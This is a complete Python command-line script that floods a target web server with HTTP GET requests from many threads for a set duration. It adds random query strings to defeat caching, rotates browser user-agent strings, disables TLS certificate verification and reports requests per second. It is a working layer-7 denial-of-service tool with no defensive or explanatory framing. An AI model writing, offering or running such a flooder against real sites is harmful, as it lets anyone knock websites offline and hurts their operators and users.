#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys, time, random, string, threading, socket, ssl
from urllib.parse import urlparse

TARGET = sys.argv[1]
THREADS = int(sys.argv[2]) if len(sys.argv) > 2 else 150
DURATION = int(sys.argv[3]) if len(sys.argv) > 3 else 840

parsed = urlparse(TARGET)
HOST = parsed.hostname
PORT = parsed.port or (443 if parsed.scheme == "https" else 80)
PATH = parsed.path or "/"
USE_SSL = parsed.scheme == "https"
SERVER_IP = socket.gethostbyname(HOST)

AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
]

sent = 0; ok = 0; fail = 0
lock = threading.Lock()
stop_at = time.time() + DURATION

def worker():
    global sent, ok, fail
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    while time.time() < stop_at:
        try:
            s = socket.create_connection((SERVER_IP, PORT), timeout=5)
            if USE_SSL:
                s = ctx.wrap_socket(s, server_hostname=HOST)
            rand = "".join(random.choices(string.ascii_letters, k=10))
            req = (
                f"GET {PATH}?{rand} HTTP/1.1\r\n"
                f"Host: {HOST}\r\n"
                f"User-Agent: {random.choice(AGENTS)}\r\n"
                "Accept: text/html,application/xhtml+xml,*/*;q=0.8\r\n"
                "Accept-Language: ru-RU,ru;q=0.9,en;q=0.8\r\n"
                "Connection: close\r\n\r\n"
            )
            s.sendall(req.encode())
            resp = s.recv(128)
            with lock:
                sent += 1
                if resp: ok += 1
                else: fail += 1
            s.close()
        except Exception:
            with lock:
                sent += 1; fail += 1

def reporter():
    global sent, ok, fail
    start = time.time()
    while time.time() < stop_at:
        time.sleep(30)
        el = time.time() - start
        with lock:
            print(f"[{el:6.0f}s] Requests: {sent} | OK: {ok} | Fail: {fail} | RPS: {sent/el:.0f}", flush=True)

print(f"[*] Target : {TARGET} ({HOST}:{PORT}) via {SERVER_IP}", flush=True)
print(f"[*] Threads: {THREADS} | Duration: {DURATION}s", flush=True)

rep = threading.Thread(target=reporter, daemon=True)
rep.start()
for _ in range(THREADS):
    t = threading.Thread(target=worker, daemon=True)
    t.start()
rep.join(timeout=DURATION + 2)
print(f"[OK] Done. Total: {sent} | OK: {ok} | Fail: {fail}", flush=True)
